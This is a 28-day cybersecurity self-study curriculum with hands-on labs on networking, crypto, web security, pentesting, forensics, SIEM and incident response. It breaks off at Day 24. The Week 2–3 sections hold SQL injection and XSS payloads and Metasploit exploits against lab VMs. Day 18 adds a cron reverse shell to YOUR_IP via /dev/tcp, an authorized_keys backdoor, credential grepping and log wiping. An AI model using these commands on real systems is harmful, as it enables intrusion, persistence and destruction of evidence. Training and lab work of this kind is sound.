# Cybersecurity Daily Study Plans

## 28-Day Curriculum with Hands-On Labs and Exercises

---

# WEEK 1: FOUNDATIONS (GOOD)

## Day 1: Networking Basics

### Learning Goals
- Understand OSI and TCP/IP models
- Know common ports and protocols
- Use basic networking commands

### Exercises

**Exercise 1:** Draw the OSI model from memory. Include all 7 layers with one example protocol for each.

**Exercise 2:** Run the following commands and record the output:

```bash
# Check your IP address
ip a                    # Linux
ipconfig                # Windows

# Test connectivity
ping -c 4 8.8.8.8

# Trace route to google.com
traceroute google.com   # Linux
tracert google.com      # Windows

# DNS lookup
nslookup google.com
dig google.com          # Linux only
```

**Exercise 3:** Identify these ports without looking:
```
22 → ___   80 → ___   443 → ___   53 → ___   21 → ___
3389 → ___  445 → ___  25 → ___  143 → ___  993 → ___
```

**Exercise 4:** What's the difference between TCP and UDP? Give 3 examples of each.

**Exercise 5:** Explain the TCP 3-way handshake. Draw it.

---

## Day 2: Operating Systems

### Learning Goals
- Navigate Linux file system
- Use essential Linux commands
- Understand file permissions

### Exercises

**Exercise 1:** Complete the Linux file system tree (fill in missing paths):
```
/       → Root
/home   → User home directories
/etc    → ___
/var    → ___
/tmp    → ___
/bin    → ___
/usr    → ___
```

**Exercise 2:** Run these commands and understand each output:

```bash
pwd
ls -la /
whoami
id
uname -a
df -h
free -h
ps aux | head -10
```

**Exercise 3:** Create this directory structure in /tmp:
```
/tmp/lab/
├── docs/
│   └── notes.txt
├── scripts/
│   └── test.sh
└── data/
    └── config.conf
```

```bash
# Create the structure:
mkdir -p /tmp/lab/{docs,scripts,data}
touch /tmp/lab/docs/notes.txt
touch /tmp/lab/scripts/test.sh
touch /tmp/lab/data/config.conf
```

**Exercise 4:** Set the following permissions:
- scripts/test.sh → rwxr-xr-x (755)
- data/config.conf → rw------- (600)
- docs/notes.txt → rw-r--r-- (644)

```bash
# Solution
chmod 755 /tmp/lab/scripts/test.sh
chmod 600 /tmp/lab/data/config.conf
chmod 644 /tmp/lab/docs/notes.txt
```

**Exercise 5:** Find all files in /etc that contain the word "password":

```bash
grep -r "password" /etc/ 2>/dev/null | head -10
```

---

## Day 3: Security Principles

### Learning Goals
- Understand the CIA triad
- Know authentication factors
- Defense in depth concept

### Exercises

**Exercise 1:** For each scenario, identify which part of the CIA triad is affected:

```
a) A hacker modifies bank transaction records → ___
b) A DDoS attack takes down a website → ___
c) An employee reads HR files they shouldn't access → ___
d) A file is encrypted by ransomware → ___
e) A man-in-the-middle intercepts emails → ___
```

**Solutions:** a) Integrity, b) Availability, c) Confidentiality, d) Availability (and integrity), e) Confidentiality

**Exercise 2:** List 5 methods for each authentication factor:
```
Something you KNOW:
1. ___
2. ___
3. ___
4. ___
5. ___

Something you HAVE:
1. ___
2. ___
3. ___
4. ___
5. ___

Something you ARE:
1. ___
2. ___
3. ___
4. ___
5. ___
```

**Exercise 3:** Draw a defense-in-depth diagram with at least 6 layers.

**Exercise 4:** Identify the type of attack:

```
a) Email claiming you won a prize, asking for bank details → ___
b) Attacker intercepts WiFi traffic to steal passwords → ___
c) Website takes your input and runs it as a database query → ___
d) Fake login page that looks like your bank → ___
e) Malware that encrypts your files and demands payment → ___
```

**Solutions:** a) Phishing, b) MITM, c) SQL Injection, d) Phishing/Spoofing, e) Ransomware

**Exercise 5:** Write a one-paragraph security policy for using company laptops in a coffee shop.

---

## Day 4: Linux Command Line

### Learning Goals
- Master essential Linux commands
- File operations and searching
- User and process management

### Exercises

**Exercise 1:** Find and kill a process:

```bash
# Start a sleep process in background
sleep 300 &

# Find its PID
ps aux | grep sleep

# Kill it
kill <PID>
```

**Exercise 2:** Practice redirection:

```bash
# Redirect output to file
echo "hello world" > output.txt

# Append to file
echo "second line" >> output.txt

# Redirect errors
ls /nonexistent 2> error.txt

# Pipe output
cat /etc/passwd | cut -d: -f1 | sort | head -10
```

**Exercise 3:** Find all files modified in the last 24 hours in /var/log:

```bash
find /var/log -mtime -1 -type f
```

**Exercise 4:** Count lines, words, and characters in a file:

```bash
wc /etc/passwd
# Output: lines words characters filename
```

**Exercise 5:** Create an alias for common commands:

```bash
# Create alias
alias ll='ls -la'
alias myip='ip a | grep inet'

# Add to ~/.bashrc to make permanent
echo "alias ll='ls -la'" >> ~/.bashrc
echo "alias myip='ip a | grep inet'" >> ~/.bashrc
source ~/.bashrc
```

---

## Day 5: Basic Network Tools

### Learning Goals
- Use Nmap for network scanning
- Capture packets with tcpdump
- Analyze network traffic

### Exercises

**Exercise 1:** Install Nmap if not installed:

```bash
sudo apt update && sudo apt install nmap -y
```

**Exercise 2:** Scan your local machine:

```bash
# Scan localhost
nmap localhost

# Scan with version detection
nmap -sV localhost

# What ports are open on your machine?
```

**Exercise 3:** Ping scan your local network:

```bash
# Find your network (look at ip a output)
# Example: if your IP is 192.168.1.50, your network is 192.168.1.0/24

nmap -sn 192.168.1.0/24
# How many devices are on your network?
# Can you identify them?
```

**Exercise 4:** Capture and analyze traffic:

```bash
# Terminal 1: Start capture
sudo tcpdump -i eth0 -c 20 -w test.pcap

# Terminal 2: Ping a website
ping -c 3 google.com

# Back to Terminal 1: Analyze the capture
tcpdump -r test.pcap
tcpdump -r test.pcap -X    # Hex dump
```

**Exercise 5:** Use netstat/ss to see active connections:

```bash
ss -tuln        # Listening ports
ss -tup         # Active connections with processes
```

---

## Day 6: Windows Security Basics

### Learning Goals
- Windows command line
- Event Viewer basics
- User and group management

### Exercises

**Exercise 1:** (If you have Windows) Run these commands:

```cmd
ipconfig /all
netstat -an
tasklist
systeminfo
whoami
net user
net localgroup administrators
```

**Exercise 2:** Learn the Windows Security Event IDs:

```
4624 → Successful logon
4625 → Failed logon
4634 → Logoff
4672 → Admin logon
4688 → New process
4720 → User created
4732 → User added to group
```

**Exercise 3:** Open Event Viewer (eventvwr.msc) and look at:
- Windows Logs → Security
- Find event ID 4624 (successful logins)
- What information is available?

**Exercise 4:** Create a new local user (Windows) or a new user in Linux:

```bash
# Linux
sudo useradd student
sudo passwd student
```

**Exercise 5:** Check user privileges:

```bash
# Linux
sudo -l    # What can you run with sudo?

# Windows
whoami /priv
```

---

## Day 7: Mini-Lab - Network Mapping

### Complete Lab: Discover Your Network

```bash
# Step 1: Find your network information
echo "=== Network Info ==="
ip a | grep -E "inet |ether"
ip route | grep default

# Step 2: Scan for live hosts
echo "=== Live Hosts ==="
nmap -sn 192.168.1.0/24 | grep "Nmap done\|for "

# Step 3: Scan each live host
echo "=== Detailed Scan ==="
for ip in $(nmap -sn 192.168.1.0/24 | grep "Nmap scan" | awk '{print $5}'); do
  echo "Scanning: $ip"
  nmap -sV -O $ip | grep -E "open|OS details|Aggressive"
  echo "---"
done

# Step 4: Document findings
echo "=== Summary ==="
echo "My IP: $(ip a | grep inet | grep -v 127.0.0.1 | awk '{print $2}')"
echo "Gateway: $(ip route | grep default | awk '{print $3}')"
echo "Devices found: $(nmap -sn 192.168.1.0/24 | grep "for " | wc -l)"
```

**Lab Report:** Write down the IPs, OS (if detected), and open ports for each device found.

---

# WEEK 2: CORE CONCEPTS (SIMPLE)

## Day 8: Cryptography Basics

### Learning Goals
- Understand symmetric vs asymmetric encryption
- Use OpenSSL commands
- Hash files and verify integrity

### Exercises

**Exercise 1:** Generate an RSA key pair:

```bash
# Generate private key
openssl genrsa -out private.pem 2048

# Extract public key
openssl rsa -in private.pem -pubout -out public.pem

# View the keys
cat private.pem
cat public.pem
```

**Exercise 2:** Encrypt and decrypt a file:

```bash
# Create a secret message
echo "This is a SECRET message" > secret.txt

# Encrypt with AES-256-CBC
openssl enc -aes-256-cbc -salt -in secret.txt -out encrypted.enc -pass pass:password123

# Decrypt
openssl enc -d -aes-256-cbc -in encrypted.enc -out decrypted.txt -pass pass:password123

# Verify
cat decrypted.txt
```

**Exercise 3:** Hash a file and verify integrity:

```bash
# Create a file
echo "Important document" > document.txt

# Get its hash
sha256sum document.txt > document.txt.sha256

# Verify (after file transfer, etc.)
sha256sum -c document.txt.sha256

# Modify the file
echo "tampered" >> document.txt

# Verify again (should fail)
sha256sum -c document.txt.sha256
```

**Exercise 4:** Create a self-signed certificate:

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes -subj "/CN=localhost"
# View the certificate
openssl x509 -in cert.pem -text -noout | head -20
```

**Exercise 5:** Explain in your own words:
- When would you use symmetric vs asymmetric encryption?
- Why is salting important for password hashing?
- What is a digital signature and how does it work?

---

## Day 9: Web Security

### Learning Goals
- Understand OWASP Top 10
- SQL injection basics
- XSS basics
- Burp Suite setup

### Exercises

**Exercise 1:** Set up Burp Suite Community Edition:

```
1. Download from portswigger.net
2. Start Burp Suite
3. Set browser proxy to 127.0.0.1:8080
4. Visit http://burpsuite to download CA cert
5. Install CA cert in browser
6. Visit an HTTP site - observe traffic in Burp
```

**Exercise 2:** Install OWASP WebGoat:

```bash
# Using Docker
docker run -p 8080:8080 webgoat/webgoat

# Or download from GitHub
git clone https://github.com/WebGoat/WebGoat
cd WebGoat
mvn clean package
```

**Exercise 3:** Try SQL injection on a test site:

```sql
-- On WebGoat SQL Injection lesson:
-- Try these inputs:

' OR '1'='1
' OR 1=1 --
admin' --
' UNION SELECT * FROM users --
```

**Exercise 4:** Try XSS on a test page:

```html
<!-- Test these payloads -->
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<p onmouseover=alert(1)>Hover me</p>
```

**Exercise 5:** Use Burp Intruder for a simple brute force test:

```
1. Capture a login request in Burp
2. Send to Intruder (Ctrl+I)
3. Mark the password field
4. Load a wordlist
5. Start attack
6. Compare response lengths
```

---

## Day 10: Cryptography Deep Dive

### Exercises

**Exercise 1:** Implement a simple Caesar cipher in Python:

```python
def caesar_cipher(text, shift):
    result = ""
    for char in text:
        if char.isalpha():
            ascii_offset = ord('A') if char.isupper() else ord('a')
            result += chr((ord(char) - ascii_offset + shift) % 26 + ascii_offset)
        else:
            result += char
    return result

text = "HELLO WORLD"
encrypted = caesar_cipher(text, 3)
decrypted = caesar_cipher(encrypted, -3)
print(f"Original: {text}")
print(f"Encrypted: {encrypted}")
print(f"Decrypted: {decrypted}")
```

**Exercise 2:** Use CyberChef (https://gchq.github.io/CyberChef/) to:

```
1. Base64 encode "Hello World"
2. Convert hex "48656c6c6f" to text
3. XOR a string with key "key"
4. Decode a JWT token
5. Calculate SHA-256 of your name
```

**Exercise 3:** Identify these hash types:

```
5d41402abc4b2a76b9719d911017c592 → ___
e99a18c428cb38d5f260853678922e03abd8e6f5 → ___
$2y$12$LJ3m4ys3Lk0TSwHnbfgT.OxKBGj5O8P9F0vN8Y0xBc1O0uS8OD3yS → ___
```

**Solutions:** MD5, SHA-1, bcrypt

**Exercise 4:** Compare hash speeds:

```bash
# Time how fast MD5 is vs SHA-256 vs bcrypt
time echo "password" | md5sum
time echo "password" | sha256sum
time echo "password" | htpasswd -n -i -B user  # bcrypt
```

**Exercise 5:** Explain to someone: "What is HTTPS and why should I use it?"

---

## Day 11: Malware & Threats

### Learning Goals
- Understand malware types
- Basic static analysis
- Phishing detection

### Exercises

**Exercise 1:** Identify the malware type:

```
a) Spreads through network, doesn't need a host file → ___
b) Disguises as a legitimate application → ___
c) Records everything you type → ___
d) Encrypts files and demands Bitcoin → ___
e) Hides deep in the OS kernel → ___
```

**Solutions:** a) Worm, b) Trojan, c) Keylogger, d) Ransomware, e) Rootkit

**Exercise 2:** Static analysis of a suspicious file:

```bash
# Download a test EICAR file (safe test file)
wget https://secure.eicar.org/eicar.com.txt

# Analyze it
file eicar.com.txt
strings eicar.com.txt
wc -c eicar.com.txt
hexdump -C eicar.com.txt

# Check its hash
sha256sum eicar.com.txt
```

**Exercise 3:** Analyze a phishing email (or examine one from your spam folder):

```
Check these items:
1. Sender email address - is it legitimate?
2. Greeting - generic or personalized?
3. Urgency - "Act now!"?
4. URLs - hover before clicking (where do they actually go?)
5. Attachments - expecting them?
6. Grammar/spelling errors
7. Requests for personal info
```

**Exercise 4:** Use VirusTotal:

```
1. Go to virustotal.com
2. Upload a file or paste a hash
3. Check the detection ratio
4. Look at the "Details" tab for file info
5. Check "Behavior" for what the file does
```

**Exercise 5:** Research a real malware sample:

```
Choose one: WannaCry, Stuxnet, NotPetya, Mirai, Emotet
Find:
- What type of malware is it?
- How did it spread?
- What damage did it cause?
- How was it stopped?
```

---

## Day 12: Authentication & Access Control

### Exercises

**Exercise 1:** Practice password cracking (on your own hashes):

```bash
# Create a test hash
echo "password123" > plain.txt
mkpasswd -m sha-512 "password123" > hash.txt

# Try to crack it
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt.gz
```

**Exercise 2:** Set up SSH key-based authentication:

```bash
# Generate key pair
ssh-keygen -t ed25519 -C "your_email@example.com"

# Copy public key to remote server
ssh-copy-id user@remote-server

# Test login (should not ask for password)
ssh user@remote-server
```

**Exercise 3:** Configure a basic firewall:

```bash
# Using UFW (Uncomplicated Firewall)
sudo ufw status
sudo ufw enable
sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow ssh
sudo ufw allow 80/tcp
sudo ufw allow 443/tcp
sudo ufw status verbose
```

**Exercise 4:** Create users with specific permissions:

```bash
# Create group and users
sudo groupadd developers
sudo useradd -m -G developers alice
sudo useradd -m -G developers bob
sudo useradd -m charlie

# Set permissions on a shared directory
sudo mkdir /opt/dev-project
sudo chown :developers /opt/dev-project
sudo chmod 770 /opt/dev-project
sudo chmod g+s /opt/dev-project  # New files inherit group
```

**Exercise 5:** Research and explain:
- What is MFA? Why is SMS-based MFA less secure than app-based?
- What is a passkey (FIDO2)?
- What is SSO and what are the risks?

---

## Day 13: Firewalls & Network Security

### Exercises

**Exercise 1:** Explore your current firewall rules:

```bash
# Linux iptables
sudo iptables -L -n -v
sudo iptables -t nat -L -n -v

# nftables (newer)
sudo nft list ruleset
```

**Exercise 2:** Create iptables rules:

```bash
# Block an IP
sudo iptables -A INPUT -s 192.168.1.100 -j DROP

# Allow only SSH from specific IP
sudo iptables -A INPUT -p tcp --dport 22 -s 192.168.1.0/24 -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 22 -j DROP

# Save rules
sudo iptables-save > /etc/iptables/rules.v4
```

**Exercise 3:** Test firewall rules with Nmap:

```bash
# From another machine (or another terminal)
nmap -sS your_ip
nmap -sU your_ip

# Before and after applying rules - what changed?
```

**Exercise 4:** Research network segmentation:

```
1. What is a DMZ?
2. What is VLAN tagging (802.1Q)?
3. How does network segmentation improve security?
4. Draw a network with: internet → firewall → DMZ (web server) → internal network (database)
```

**Exercise 5:** Set up a simple VPN (WireGuard):

```bash
# Install WireGuard
sudo apt install wireguard -y

# Generate keys
wg genkey | sudo tee /etc/wireguard/server.key
sudo cat /etc/wireguard/server.key | wg pubkey | sudo tee /etc/wireguard/server.pub
```

---

## Day 14: Mini-Lab - Web App Reconnaissance

### Complete Lab

```bash
# Target: WebGoat or a test site like testphp.vulnweb.com

# Step 1: Initial recon
echo "=== Web Recon Lab ==="
TARGET="http://testphp.vulnweb.com"

# Step 2: Basic information gathering
echo "1. WHOIS"
whois $(echo $TARGET | cut -d/ -f3) 2>/dev/null | head -20

echo "2. DNS info"
dig $(echo $TARGET | cut -d/ -f3) ANY | head -20

echo "3. Web server info"
curl -I $TARGET

# Step 3: Directory enumeration
echo "4. Directory scanning"
gobuster dir -u $TARGET -w /usr/share/wordlists/dirb/common.txt -t 50 2>/dev/null || \
  echo "Install gobuster: sudo apt install gobuster"

# Step 4: Web vulnerability scan
echo "5. Nikto scan"
nikto -h $TARGET 2>/dev/null | head -30

# Step 5: Manual inspection with curl
echo "6. Manual inspection"
curl -s $TARGET | head -50
curl -s $TARGET | grep -i "password\|admin\|login\|user" | head -10
```

**Lab Report:**
```
Target URL: ___
Web server: ___
Technologies found: ___
Interesting directories: ___
Potential vulnerabilities: ___
Screenshots of Burp interception: ___
```

---

# WEEK 3: ADVANCED (COMPLEX)

## Day 15: Penetration Testing Methodology

### Learning Goals
- Understand the pentest process
- Write a pentest plan
- Use Metasploit

### Exercises

**Exercise 1:** Write a penetration testing plan for a fictional company "ABC Corp":

```
Scope: Web application at https://abc-corp.com, internal network 10.10.10.0/24
Rules: No DoS attacks, no social engineering, business hours only

Your plan should include:
1. Reconnaissance phase - what tools and techniques?
2. Scanning phase - what scans?
3. Enumeration phase - what to look for?
4. Exploitation phase - approach?
5. Post-exploitation - what to document?
6. Reporting - what to include?
```

**Exercise 2:** Start and explore Metasploit:

```bash
msfconsole

# In msfconsole:
help
search type:exploit
search platform:windows type:exploit
search cve:2021

show payloads
show auxiliary
```

**Exercise 3:** Use a Metasploit auxiliary module:

```bash
msfconsole
use auxiliary/scanner/portscan/tcp
show options
set RHOSTS 192.168.1.1
set PORTS 1-1000
run
```

**Exercise 4:** Research and explain:

```
1. What is the difference between black-box, white-box, and gray-box testing?
2. What is a "zero-day" vulnerability?
3. What is CVE and CVSS?
4. What is the difference between a vulnerability assessment and a penetration test?
```

**Exercise 5:** Create a testing methodology checklist:

```
[ ] Reconnaissance
  [ ] Passive OSINT
  [ ] Active scanning
[ ] Enumeration
  [ ] Port scanning
  [ ] Service enumeration
[ ] ... (continue all phases)
```

---

## Day 16: Scanning & Enumeration

### Exercises

**Exercise 1:** Install Metasploitable 2 (vulnerable VM):

```
1. Download from: https://sourceforge.net/projects/metasploitable/
2. Import into VirtualBox or VMware
3. Set network to NAT or Host-Only
4. Boot and note the IP
```

**Exercise 2:** Full scan of Metasploitable 2:

```bash
# Replace METASPLOITABLE_IP with actual IP
nmap -sS -sV -sC -p- -O METASPLOITABLE_IP -oA metasploitable_scan

# View results
cat metasploitable_scan.nmap
```

**Exercise 3:** Enumerate specific services:

```bash
# HTTP enumeration
nmap --script=http-enum -p 80 METASPLOITABLE_IP

# SMB enumeration
nmap --script=smb-enum-shares -p 445 METASPLOITABLE_IP
nmap --script=smb-os-discovery -p 445 METASPLOITABLE_IP

# FTP enumeration
nmap --script=ftp-anon -p 21 METASPLOITABLE_IP

# MySQL enumeration
nmap --script=mysql-info -p 3306 METASPLOITABLE_IP
```

**Exercise 4:** Service version-based vulnerability search:

```bash
# For each service found, search for known vulnerabilities
# Example: vsftpd 2.3.4
searchsploit vsftpd 2.3.4

# Or use the search in msfconsole
msfconsole -q -x "search vsftpd 2.3.4; exit"
```

**Exercise 5:** Document all findings in a structured report:

```
Host: xxx.xxx.xxx.xxx
Open Ports:
  21/tcp  → FTP (vsftpd 2.3.4)
  22/tcp  → SSH (OpenSSH 4.7p1)
  80/tcp  → HTTP (Apache httpd 2.2.8)
  ...

Vulnerabilities Found:
  1. vsftpd 2.3.4 - Backdoor vulnerability (CVE-2011-2523)
  2. Apache 2.2.8 - ... 

Exploit Suggestions:
  1. ...
```

---

## Day 17: Exploitation

### Exercises

**Exercise 1:** Exploit vsftpd on Metasploitable 2:

```bash
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS METASPLOITABLE_IP
check
exploit

# If successful:
whoami
pwd
id
```

**Exercise 2:** Exploit UnrealIRCd:

```bash
msfconsole
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS METASPLOITABLE_IP
set RPORT 6667
check
exploit
```

**Exercise 3:** Exploit Samba (CVE-2007-2447):

```bash
msfconsole
use exploit/multi/samba/usermap_script
set RHOSTS METASPLOITABLE_IP
set payload cmd/unix/reverse
set LHOST YOUR_IP
set LPORT 4444
exploit
```

**Exercise 4:** After getting a shell, enumerate the system:

```bash
# Basic enumeration
whoami
id
uname -a
cat /etc/passwd
cat /etc/shadow (if root)
ls -la /home
netstat -tuln
ps aux
```

**Exercise 5:** Document the exploitation process:

```
Target: ___
Vulnerability: ___
Exploit used: ___
Payload: ___
Access gained: user/root
Sensitive data found: ___
```

---

## Day 18: Post-Exploitation

### Exercises

**Exercise 1:** Privilege escalation on Metasploitable 2:

```bash
# Check kernel version
uname -a

# Check sudo privileges
sudo -l

# Check SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Check writable directories
find / -writable -type d 2>/dev/null | head -20

# Check for interesting files
find / -name "*.txt" -o -name "*.conf" -o -name "*.log" 2>/dev/null | head -20
```

**Exercise 2:** Search for credentials in files:

```bash
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /home/ 2>/dev/null
grep -r "password" /var/www/ 2>/dev/null
grep -r "passwd\|secret\|login" /home/ 2>/dev/null
```

**Exercise 3:** Create a persistence mechanism:

```bash
# Add SSH key for persistence
mkdir -p ~/.ssh
echo "YOUR_PUBLIC_KEY" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
chmod 700 ~/.ssh

# Create a cron job for reverse shell
echo "* * * * * bash -i >& /dev/tcp/YOUR_IP/4444 0>&1" >> /tmp/cronjob
crontab /tmp/cronjob
```

**Exercise 4:** Pivot through the compromised machine:

```bash
# From the compromised machine, scan internal network
ssh -L 8080:internal-server:80 user@compromised
# Now access localhost:8080 to reach the internal server
```

**Exercise 5:** Clean up evidence (cover your tracks):

```bash
# Clear bash history
history -c
cat /dev/null > ~/.bash_history

# Remove logs (requires root)
cat /dev/null > /var/log/auth.log
cat /dev/null > /var/log/syslog

# Remove temporary files
rm -rf /tmp/exploit/
```

---

## Day 19: Digital Forensics

### Exercises

**Exercise 1:** Create a forensic image of a USB drive (or use a test image):

```bash
# Create a test image with dd
dd if=/dev/zero of=test_disk.img bs=1M count=100

# Create partitions and file system (on the image)
# or use a real USB drive (careful with dd!)
```

**Exercise 2:** Use forensic tools on an image:

```bash
# Check file system type
file test_disk.img

# List files (if formatted)
sudo mount -o loop test_disk.img /mnt/forensic
ls -la /mnt/forensic
sudo umount /mnt/forensic
```

**Exercise 3:** Recover deleted files with foremost:

```bash
# If you have a disk image with known content
foremost -i disk_image.dd -o recovered/
ls -la recovered/
```

**Exercise 4:** Analyze a network capture:

```bash
# Use the test.pcap from Day 5
tshark -r test.pcap -Y "http" -T fields -e http.host -e http.request.uri
tshark -r test.pcap -Y "dns" -T fields -e dns.qry.name
tshark -r test.pcap -z io,phs  # Protocol hierarchy
```

**Exercise 5:** Create a forensic timeline:

```bash
# Using Sleuth Kit
# Create body file from disk image
fls -r -m / -o 2048 disk_image.dd > body.txt

# Create timeline
mactime -b body.txt > timeline.csv

# Analyze timeline
head -50 timeline.csv
```

---

## Day 20: Log Analysis & SIEM

### Exercises

**Exercise 1:** Analyze system logs for signs of compromise:

```bash
# Check for failed SSH logins
cat /var/log/auth.log | grep "Failed password" | head -20

# Count failed logins by IP
cat /var/log/auth.log | grep "Failed password" | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn

# Check for successful SSH logins
cat /var/log/auth.log | grep "Accepted password" | head -20

# Check for sudo usage
cat /var/log/auth.log | grep "sudo" | head -20
```

**Exercise 2:** Monitor real-time logs:

```bash
# Watch auth logs in real time
sudo tail -f /var/log/auth.log

# In another terminal, try SSH to localhost
ssh localhost
# Watch the log entries appear
```

**Exercise 3:** Set up a simple log monitoring script:

```bash
#!/bin/bash
# log_monitor.sh
LOG_FILE="/var/log/auth.log"
ALERT_EMAIL="admin@example.com"

echo "Monitoring $LOG_FILE for failed SSH attempts..."

tail -f $LOG_FILE | while read line; do
  if echo "$line" | grep -q "Failed password"; then
    IP=$(echo "$line" | grep -oP '\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b' | tail -1)
    echo "[ALERT] Failed SSH login from $IP at $(date)"
    # Uncomment to send email alert
    # echo "Failed SSH from $IP" | mail -s "SSH Alert" $ALERT_EMAIL
  fi
done
```

**Exercise 4:** Install and explore a SIEM (Splunk Free):

```bash
# Download Splunk Free
wget -O splunk.deb "https://download.splunk.com/products/splunk/releases/8.2.6/linux/splunk-8.2.6-a6fe1f89079e-linux-2.6-amd64.deb"
sudo dpkg -i splunk.deb

# Start Splunk
sudo /opt/splunk/bin/splunk start --accept-license

# Access at http://localhost:8000
```

**Exercise 5:** Create a simple correlation rule:

```
Rule: Multiple failed logins followed by success
Condition: >5 failed logins (EventCode 4625) from same IP within 5 minutes
Followed by: Successful login (EventCode 4624) within next minute
Action: Alert SOC, block IP for 1 hour
```

---

## Day 21: Mini-Project - Full Pentest Walkthrough

### Complete Lab: Penetrate Metasploitable 2

```bash
# Full pentest from start to finish

# Phase 1: Reconnaissance
echo "=== Phase 1: Reconnaissance ==="
nmap -sn 192.168.1.0/24 | grep "for "

# Phase 2: Scanning
echo "=== Phase 2: Scanning ==="
nmap -sV -sC -p- -O METASPLOITABLE_IP -oA pentest_report

# Phase 3: Enumeration
echo "=== Phase 3: Enumeration ==="
nmap --script=http-enum -p 80 METASPLOITABLE_IP
nmap --script=smb-enum* -p 445 METASPLOITABLE_IP

# Phase 4: Exploitation
echo "=== Phase 4: Exploitation ==="
echo "Try: vsftpd, UnrealIRCd, Samba, or PHP-CGI"

# Phase 5: Post-Exploitation
echo "=== Phase 5: Post-Exploitation ==="
echo "Escalate privileges, find flags, document everything"

# Phase 6: Documentation
echo "=== Phase 6: Documentation ==="
echo "Create a professional pentest report"
```

**Pentest Report Template:**
```
# Penetration Test Report
Date: ___
Target: ___
Tester: ___

## Executive Summary
[Brief overview of findings]

## Scope
[What was tested]

## Methodology
[Approach used]

## Findings
### Critical
- [Finding 1]
- [Finding 2]

### High
- [Finding 3]

### Medium
- [Finding 4]

## Technical Details
[Ports, services, exploits used]

## Recommendations
[How to fix each finding]

## Evidence
[Screenshots, command outputs]
```

---

# WEEK 4: PROFESSIONAL (DETAILED)

## Day 22: Incident Response

### Learning Goals
- Understand the IR process
- Create an IR playbook
- Practice triage

### Exercises

**Exercise 1:** Create an incident response playbook for ransomware:

```
# Ransomware Incident Playbook

1. DETECTION
   - User reports encrypted files
   - Ransom note found
   - Alert from EDR/SIEM

2. INITIAL ACTIONS
   - Confirm incident (check file extensions, ransom note)
   - Log ticket with details
   - Notify incident response team

3. CONTAINMENT
   - Isolate affected system from network
   - Disable network shares
   - Preserve evidence (memory capture)
   - [Continue...]
```

**Exercise 2:** Practice triage on a scenario:

```
Scenario: Employee reports "My files are turning into .encrypted files
and there's a message saying to pay 0.5 Bitcoin"

Your triage:
1. Is this ransomware? Y/N
2. What's your first action?
3. Who do you notify?
4. What evidence do you preserve?
5. How do you contain it?
```

**Exercise 3:** Create an IR checklist:

```
[ ] Isolate affected system
[ ] Preserve memory
[ ] Capture disk image
[ ] Collect logs
[ ] Identify IOC
[ ] Determine scope
[ ] Block malicious IPs
[ ] Reset affected credentials
[ ] Notify stakeholders
[ ] Document everything
```

**Exercise 4:** Analyze a common attack chain:

```
Technique: Spear phishing → Malware download → C2 communication → Data exfiltration

For each stage, identify:
1. What detection opportunity exists?
2. What prevention measure could stop it?
3. What containment action to take?
```

**Exercise 5:** Research and summarize a real incident response case study.

---

## Day 23: SIEM & SOC Operations

### Exercises

**Exercise 1:** Set up a basic SIEM environment:

```bash
# Using Elastic Stack (free)
# Option 1: Elastic Cloud (free trial)
# Option 2: Local installation with Docker

# Using Docker
docker run -d --name elasticsearch -p 9200:9200 -e "discovery.type=single-node" elasticsearch:8.10.0
docker run -d --name kibana -p 5601:5601 --link elasticsearch kibana:8.10.0
```

**Exercise 2:** Create SIEM search queries (Splunk format):

```
Scenario 1: Find all failed logins in the last 24 hours
Query: index=windows EventCode=4625 | stats count by Account_Name, Source_Network_Address

Scenario 2: Detect port scanning
Query: index=firewall | stats count by src_ip | where count > 100

Scenario 3: Find outbound connections to known bad IPs
Query: index=proxy dest_ip IN (threat_intel_list) | stats count by src_ip, dest_ip
```

**Exercise 3:** Create a SOC alert triage workflow:

```
ALERT: Multiple Failed Logins (EventCode 4625)

TRIAGE STEPS:
1. Check source IP - internal or external?
2. Check username - valid account or random?
3. Check time pattern - sporadic or automated?
4. Check for successful login after failures
5. Check if account is privileged
6. Check other systems for same IP activity

DECISION:
- If from external + automated + no success → likely scanning (log)
- If from internal + valid users + intermittent → possible credential issue
- If from external + eventually successful → COMPROMISE (escalate)
```

**Exercise 4:** Set up a simple alert with scripting:

```bash
#!/bin/bash
# Monitor for suspicious outbound connections
THRESHOLD=10
INTERVAL=300  # 5 minutes

while true; do
  CONNECTIONS=$(ss -tup | grep -c "ESTAB")
  echo "$(date): $CONNECTIONS established connections"

  if [ "$CONNECTIONS" -gt "$THRESHOLD" ]; then
    echo "ALERT: High number of connections ($CONNECTIONS)"
    ss -tup | head -20
  fi

  sleep $INTERVAL
done
```

**Exercise 5:** Create a SOC shift report template:

```
# SOC Shift Report
Date: ___
Shift: Day/Evening/Night
Analyst: ___

## Summary
- Incidents handled: ___
- Escalated: ___
- False positives: ___

## Notable Events
[Describe]

## Open Cases
[Case IDs]

## Handover Notes
[Items for next shift]
```

---

## Day 24: Threat Intelligence

### Exercises

**Exercise 1:** Research a current threat:

```bash
# Check these sources daily:
# https://thehackernews.com/
# https://www.bleepingcomputer.com/
# https://twitter.com/abuse_ch
# https://www.cisa.gov/known-exploited-vulnerabilities-catalog

# Find one current threat and summarize:
THREAT: ___
Type: ___
Affected systems: ___
Impact: ___
Mitigation: ___
```

**Exercise 2:** Use threat intelligence platforms:

```
1. MITRE ATT&CK - https://attack.mitre.org/
   - Look up a technique (e.g., T1566 - Phishing)
   - What are the sub-techniques?
   - What are the mitigations?
   - How do you detect it?

2. VirusTotal - https://www.virustotal.com/
   - Search for a known malware hash
   - Check the community comments
   - Look at the relationship graph

3. Shodan - https://www.shodan.io/
   - Search for "default password" devices
   - Search for open Elasticsearch instances
```

**Exercise 3:** Create an adversary profile:

```
Adversary: APT29 (Cozy Bear)
Country: Russia
Motivation: Political intelligence
Known TTPs:
- Spear phishing
- Living off the land
- PowerShell backdoors
- [Research more]

Common IOCs:
- IP ranges
- Domain patterns
- File hashes
- Tool signatures
```

**Exercise 4:** Set up threat feed collection:

